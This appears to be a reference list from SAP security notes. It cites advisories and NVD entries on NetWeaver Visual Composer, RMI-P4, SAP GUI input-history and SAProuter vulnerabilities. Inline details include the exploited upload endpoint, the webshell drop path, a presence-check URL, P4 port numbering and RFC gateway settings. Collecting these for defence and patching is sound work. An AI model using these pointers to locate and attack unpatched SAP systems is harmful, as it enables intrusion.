- Rapid7 ETR, active exploitation of CVE-2025-31324 (endpoint `/developmentserver/metadatauploader`; webshell drop path `j2ee/cluster/apps/sap.com/irj/servlet_jsp/irj/root`; presence check `/nwa/sysinfo` for `VCFRAMEWORK.SCA`; SAP Notes 3594142 and 2501341) — https://www.rapid7.com/blog/post/2025/04/28/etr-active-exploitation-of-sap-netweaver-visual-composer-cve-2025-31324/
- CSA Singapore AL-2025-040, SAP NetWeaver Visual Composer Metadata Uploader — https://www.csa.gov.sg/alerts-and-advisories/alerts/al-2025-040/
- NVD, CVE-2025-42999 (Visual Composer insecure deserialization, CWE-502; SAP Note 3604119) — https://nvd.nist.gov/vuln/detail/CVE-2025-42999
- Arctic Wolf, CVE-2025-42999 follow-up to CVE-2025-31324 — https://arcticwolf.com/resources/blog/follow-up-cve-2025-42999/
- NVD, CVE-2025-42944 (NetWeaver RMI-P4 insecure deserialization; SAP Note 3634501) — https://nvd.nist.gov/vuln/detail/CVE-2025-42944
- CSA Singapore AL-2025-090, critical NetWeaver vulnerabilities (RMI-P4 SERVERCORE 7.50; Sept 2025 patch day) — https://www.csa.gov.sg/alerts-and-advisories/alerts/al-2025-090/
- NVD, CVE-2025-0055 (SAP GUI for Windows input-history weak encryption, CWE-497) — https://nvd.nist.gov/vuln/detail/CVE-2025-0055
- NVD, CVE-2025-0056 (SAP GUI for Java input-history plaintext) — https://nvd.nist.gov/vuln/detail/CVE-2025-0056
- Infosecurity Magazine, SAP GUI input-history weak encryption (Pathlock research; XOR vs. serialized-plaintext; GUI Win 8.00 PL9 / Java 7.80 PL9/8.10; CVE-2025-0059 HTML variant) — https://www.infosecurity-magazine.com/news/sap-gui-vulnerable-weak-encryption/
- SEC Consult / SAP Note 3158375, CVE-2022-27668 SAProuter loopback-admin bypass — https://nvd.nist.gov/vuln/detail/CVE-2022-27668
- help.sap.com, RFC gateway security — `gw/reg_info`→reginfo, `gw/sec_info`→secinfo, `gw/acl_mode` (0 = no restriction, 1 = same-system) — https://help.sap.com/saphelp_nw73/helpdata/en/48/ad5b358bc96744e10000000a421937/content.htm
- help.sap.com, AS Java port numbering — P4 on `5NN04` (50004) — https://help.sap.com/saphelp_nwce72/helpdata/en/a2/f9d7fed2adc340ab462ae159d19509/content.htm
- Companion overview: [[sap|SAP]] — anatomy, port arithmetic, and the SAProuter section.
